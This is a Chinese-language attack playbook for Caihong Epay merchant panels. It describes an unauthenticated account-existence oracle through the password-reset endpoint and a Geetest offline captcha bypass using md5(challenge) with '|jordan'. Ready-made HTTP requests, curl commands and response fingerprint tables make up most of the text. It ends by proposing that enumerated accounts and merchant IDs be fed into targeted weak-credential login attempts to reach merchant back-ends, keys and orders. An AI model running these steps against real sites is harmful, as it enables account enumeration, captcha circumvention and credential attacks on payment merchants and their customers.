# 易支付商户端账号存在性 oracle（双通道：act=findpwd 直判 + act=sendcode2 越 Geetest 闸）

零凭据枚举「某邮箱/手机号是否为本站注册商户」。两条通道互补，同站通常至少一条可用。

## 适用前提

- 目标为彩虹易支付（epay）系商户端 PHP 面板，`/user/findpwd.php` 与 `/user/ajax.php` 可达。
- 零账号、零 Cookie；只需能访问目标。
- **必须 `curl --noproxy '*'` 直连**（平台/本地代理会改写响应，造成假阴性）。
- 每请求新建 `PHPSESSID` 并现取 `csrf_token`（32 hex，与 PHPSESSID 绑定，需 `-b/-c` 同一 cookie jar）。
- 授权约束：只做少量非字典候选判定；串行 ≥3s、候选间隔 ≥11s；不做区间枚举。

## 通道 A（首选，最快）：act=findpwd 零验证码直判

### 步骤 0：取会话与 csrf_token

```http
GET https://<target>/user/findpwd.php HTTP/2
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) ... Chrome/131.0.0.0
(no Cookie)
```

→ `200`，`Set-Cookie: PHPSESSID=<新会话>`，页面含：

- `<input type="hidden" name="csrf_token" value="<32hex>">`
- `<select name="type"><option value="email">...<option value="phone">`
- `<input name="account">`、`<input name="code">`、`<input name="pwd">`、`<input name="pwd2">`
- 页内 JS 提交目标为 `ajax.php?act=findpwd`

### 步骤 1：主判据（二值差分）

```http
POST https://<target>/user/ajax.php?act=findpwd HTTP/2
Host: <target>
Cookie: PHPSESSID=<上一步会话>
X-Requested-With: XMLHttpRequest
Referer: https://<target>/user/findpwd.php
Origin: https://<target>
Content-Type: application/x-www-form-urlencoded

type=email&account=<EMAIL>&code=123456&pwd=NewPass843aa&pwd2=NewPass843aa&enc=0&csrf_token=<32hex>
```

| 响应 | 含义 |
|---|---|
| `200 / 74B` `{"code":-1,"msg":"请重新获取验证码！"}` | **账号存在**（已跳过账号查询，进入 code 校验分支） |
| `200 / 50B` `{"code":-1,"msg":"该邮箱未找到注册商户"}` | 邮箱不存在 |
| `200 / 53B` `{"code":-1,"msg":"该手机号未找到注册商户"}` | 手机号不存在（`type=phone&account=<11位>`） |
| `200 / 41B` `{"msg":"手机号码不正确"}` | 手机号格式不合法（格式校验在前，不影响 11 位号判定） |

### 步骤 2：稳定性与频控判定

对同一存在账号连续提交 15 次：15/15 均 `200/74B`；对多个不存在邮箱共 14 次：14/14 均 `200/50B`。连续 24 次（12 同目标 + 12 混合）无 429、无锁定、无验证码升级、无 `Set-Cookie`，单请求 0.26–1.77s 无衰减。

### 步骤 3：两个必须做的对照

1. **登录口无此 oracle**：`POST /user/ajax.php?act=login`，`type=1&user=<X>&pass=WrongPass843aa&enc=0&csrf_token=<...>`，对存在账号 / 不存在账号 / 任意数字均返回逐字相同 `200/80B {"code":-1,"msg":"用户名或密码不正确！"}`。→ 说明该实现下 `findpwd` 是站内唯一可用的账号枚举通道（sendcode2 是第二通道，见下）。
2. **不需要 Geetest**：上述 `findpwd` 请求体完全不含 `geetest_*`，仍直达账号查询分支；而同站 `act=sendcode` / `act=sendcode2` 缺 Geetest 时返回「验证加载失败」，证明 `findpwd` 路径确实没有该前置。

## 通道 B（findpwd 被关时的等价通道）：act=sendcode2 越 Geetest offline 闸

该接口**确实有**验证码前置，但站方处于 Geetest **offline 降级档**，本地 `md5(challenge)+"|jordan"` 即可穿门，
请求落到 `pre_user` 表的 email/phone 查询，返回与通道 A 同一套「未找到注册商户」文案。

### 1) 取挑战，判 offline

```bash
curl -sS -k --noproxy '*' -b cj.txt -c cj.txt \
  "https://<target>/user/ajax.php?act=captcha&t=$(date +%s%3N)" \
  -H 'X-Requested-With: XMLHttpRequest' \
  -H "Referer: https://<target>/user/login.php" -H "Origin: https://<target>"
```

```json
200 / 131B
{"success":0,"gt":"e10adc3949ba59abbe56e057f20f883e","challenge":"<32hex>","new_captcha":true,"version":0}
```

判 offline 只看 `success=0`。`gt` 可为常量 `md5("123456")=e10adc3949ba59abbe56e057f20f883e`
（本地 `printf '123456' | md5sum` 自验），**也可为空串 `""`** —— 两种都算 offline，别拿「gt 非空」当前提。

### 2) 三档对照（缺一不可，用于排除「压根不校验」）

```bash
CH=<challenge>; V=$(printf '%s' "$CH" | md5sum | cut -d' ' -f1); S="$V|jordan"
VW=$(printf '%s%s' 'e10adc3949ba59abbe56e057f20f883e' "$CH" | md5sum | cut -d' ' -f1)  # 错公式
```

| 档 | 请求体 | 期望响应 | 含义 |
|---|---|---|---|
| 1 | `type=email&sendto=<probe>&csrf_token=<fresh>`（无任何 `geetest_*`） | `200/38B` `{"code":-1,"msg":"验证加载失败"}` | 验证码层，说明门确实挂着 |
| 2 | 追加 `geetest_challenge=$CH&geetest_validate=$VW&geetest_seccode=$VW%7Cjordan`（错公式） | `200/50B` `{"code":-1,"msg":"验证失败，请重新验证"}` | 仍验证码层，说明是**等值比对**而非字段非空检查 |
| 3 | 追加 `geetest_challenge=$CH&geetest_validate=$V&geetest_seccode=$V%7Cjordan`（正确公式） | `200/50B` `{"code":-1,"msg":"该邮箱未找到注册商户"}` | **业务层 = 已越闸，落到 pre_user 查询** |

手机号分支同样有效：`type=phone&sendto=<11位>` + 正确公式 → `200/53B {"code":-1,"msg":"该手机号未找到注册商户"}`。

### 3) 源码印证（同版 epay 源码，离线零发包）

- `user/ajax.php` 的 `case 'sendcode2'`：先 `if(!isset($_SESSION['gtserver']))exit('{"code":-1,"msg":"验证加载失败"}')`，
  再 `if(!verify_captcha())exit('{"code":-1,"msg":"验证失败，请重新验证"}')`，
  随后 phone/email 两分支 `select * from pre_user where phone=/email=` 判存在性后 exit「未找到注册商户」。
- `includes/functions.php` 的 `verify_captcha()`：`captcha_version!=1 && $_SESSION['gtserver']!=1` 时走
  `$GtSdk->fail_validate($_POST['geetest_challenge'],$_POST['geetest_validate'],$_POST['geetest_seccode'])`
  —— 官方 failback 分支只做 `md5(challenge)` 等值比对，与档 2/档 3 的文案二分完全吻合。

### 4) 两档通道的选择顺序

先打通道 A（1 发定论，无需公式）；若 A 返回「请先获取验证码」以外的拒绝（说明该站关了 findpwd 或加了闸），
再走通道 B（需要多 2 发：取 challenge + 三档对照）。两通道判据文案相同，可交叉验证。

## 常见失败原因

- 未带 `csrf_token` 或复用了上一个 `PHPSESSID`：返回验证失败/跳转，不是账号不存在。
- **通道 A** 请求体里塞了 `geetest_*` 字段：可能反而触发人机校验分支。
- **通道 B** 缺 `Referer` / `Origin` / `X-Requested-With`：403 或 12B `{"code":403}`，属门控拒绝，不是验证码结论。
- **通道 B** 用错公式 `md5(gt+challenge)`：会停在「验证失败，请重新验证」，别当成站已修复。
- 看到 `gt` 为空串就判「不支持 offline」：错，空串是第二种 offline 表象。
- 走代理：响应被改写，文案/字节数失真（本类目标最常见假阴性）。
- 若存在/不存在均返回同一文案：站点已修复，此条不成立。
- 邮件网关可能不可用（真实账号发码也失败），但账号存在性判定不依赖真实发信。

## 影响边界与延伸

- 输出「账号名」（邮箱/手机号）这一半；同站 `/api.php?act=query` 的 pid 存在性 oracle 输出「商户号」那一半（实测 pid=1000 为真实商户）。
- 两者合并后可直接对 `/user/ajax.php?act=login` 发起定向弱凭据验证，直达商户后台与密钥/订单面。
  ⚠ 但**登录面是否挂验证码要单独判**：同族存在「登录面压根没装极验（`var captcha_open = 0;`、CSRF 校验被注释）」
  与「登录面真实校验但可被 offline 公式穿透」两种相反形态，别把账号 oracle 的结论直接套到登录面。
- 仅做存在性判定，未取得任何口令，未提交任何有效重置 code，未改变任何口令，未真正收到邮件/短信。